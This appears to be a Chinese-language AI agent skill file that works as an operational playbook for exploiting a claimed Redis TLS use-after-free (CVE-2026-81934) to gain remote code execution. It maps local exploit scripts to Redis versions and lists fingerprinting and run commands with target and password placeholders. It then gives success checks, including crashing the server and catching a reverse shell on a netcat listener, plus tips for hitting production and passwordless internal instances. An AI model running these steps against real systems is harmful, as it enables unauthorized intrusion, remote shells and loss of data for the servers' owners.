---
name: redis-tls-uaf-rce
aliases: ["redis开了tls怎么打", "加密端口还能打通吗", "tls那条路有现成脚本", "释放后重用怎么打成命令"]
description: "Use when 打 Redis TLS：UAF 到 RCE，5 版本 PoC。"
version: 1.0.0
tags: [redis, redis-tls, tls, uaf, use-after-free, tlsprocesspendingdata, heap-overflow, tdigest, topk, wild-free, 81934, 6380, 6379, authenticated-rce, 8.8.2, 8.2.9, 7.4.11, berabuddies]
---

# Redis TLS UAF → RCE（CVE-2026-81934）

## 影响面

```
< 8.8.2 / < 8.2.9 / < 8.4.6 / < 8.6.6 / < 8.10.1 / < 7.4.11
CVSS 9.8 · CWE-416
```

**只影响 TLS 模式**（`tls-port`，常 6380）。**需要 AUTH** —— 但是内网 Redis 大把没密码，
而且能打到这一个点的人手里通常已经有凭据。

## 根因

`tlsProcessPendingData()` 处理 TLS pending-data 列表时，list iterator **一直持着一个 stale
reference** 指向已被命令处理释放的 node。后续遍历就用这个 freed pointer → UAF。
控制堆布局后转为代码执行。

## PoC → 版本映射（全在本地）

```
TGSEC-Qtzuu/domains/0day-exploits/redis/CVE-2026-81934/exploit/
  A_exploit_stock.py    Redis 6.2.22     基线，最稳
  P74_exploit.py        Redis 7.4.9
  P86_exploit.py        Redis 8.6.4
  P88W_exploit.py       Redis 8.8.0      TDigest 堆溢出路线
  T88_exploit.py        Redis 8.8.0/8.8.1  TopK wild free 路线
```

## 打之前先鉴版

```bash
redis-cli -h T -p 6380 --tls --insecure INFO server 2>/dev/null | grep redis_version
# 或
nmap -sV -p6380 --script ssl-enum-ciphers T
```

| 版本 | 用哪个 |
|---|---|
| 6.2.22 | `A_exploit_stock.py` |
| 7.4.x < 7.4.11 | `P74_exploit.py` |
| 8.6.x < 8.6.6 | `P86_exploit.py` |
| 8.8.0 | `P88W` 或 `T88`（T88 命中率更高） |
| 8.8.1 | `T88_exploit.py` |

## 执行

```bash
# 依赖
/usr/bin/python3 -c 'import pwn' 2>/dev/null || /usr/bin/python3 -m pip install --break-system-packages pwntools

# 跑（换成实际目标与密码）
cd TGSEC-Qtzuu/domains/0day-exploits/redis/CVE-2026-81934/exploit
/usr/bin/python3 A_exploit_stock.py --host T --port 6380 --tls --password '<PWD>'
```

## 判据

**L1（崩溃即命中）**：
```bash
# 打之前先量基线
dmesg -c >/dev/null; sleep 1
# 打之后
redis-cli -h T -p 6380 --tls --insecure PING
# 无响应 / connection reset + 服务端 dmesg 有 segv in tlsProcessPendingData = UAF 触发
dmesg | tail -20 | grep -i 'redis\|segv'
```

**L2（代码执行）**：PoC 里回连地址改成自己的监听 → `nc -lvnp 4444` 收到 shell。

**L3（不崩但 UAF）**：`CONFIG SET maxmemory` 改大缩小逼 GC，或并发多个 client 挤堆。

## 坑

- **必须 TLS**。非 TLS 端口（普通 6379）打不中，别浪费参数。
- 版本跨差太大不要混用 PoC：8.x 的堆布局与 6.x 完全不同，跑错就只是崩。
- `P88W`（TDigest）和 `T88`（TopK）是两条独立路径，同一个 8.8.0 两个都可能命中，
  优先 `T88`（wild free 不需要精确控堆）。
- 打之前先 `CONFIG GET save` 看是否有 RDB 落盘 → 服务重启会把 UAF 状态清掉，要连续打。
- 生产 Redis 打崩会丢内存数据 —— 先 `BGSAVE` 或确认已有 AOF（这是你自己的取舍）。
- TLS 握手失败的假象：`--tls` 但服务器只开 `tls-port` 不开 `port` 时，普通客户端看到的是 timeout，
  用 `openssl s_client -connect T:6380` 确认是 TLS 服务再打。

## 关联

`middleware-unauth`（27017/9200/11211 同类未授权中间件）、`infra-credential-replay`、`2026-multi-product-1day-pack`。
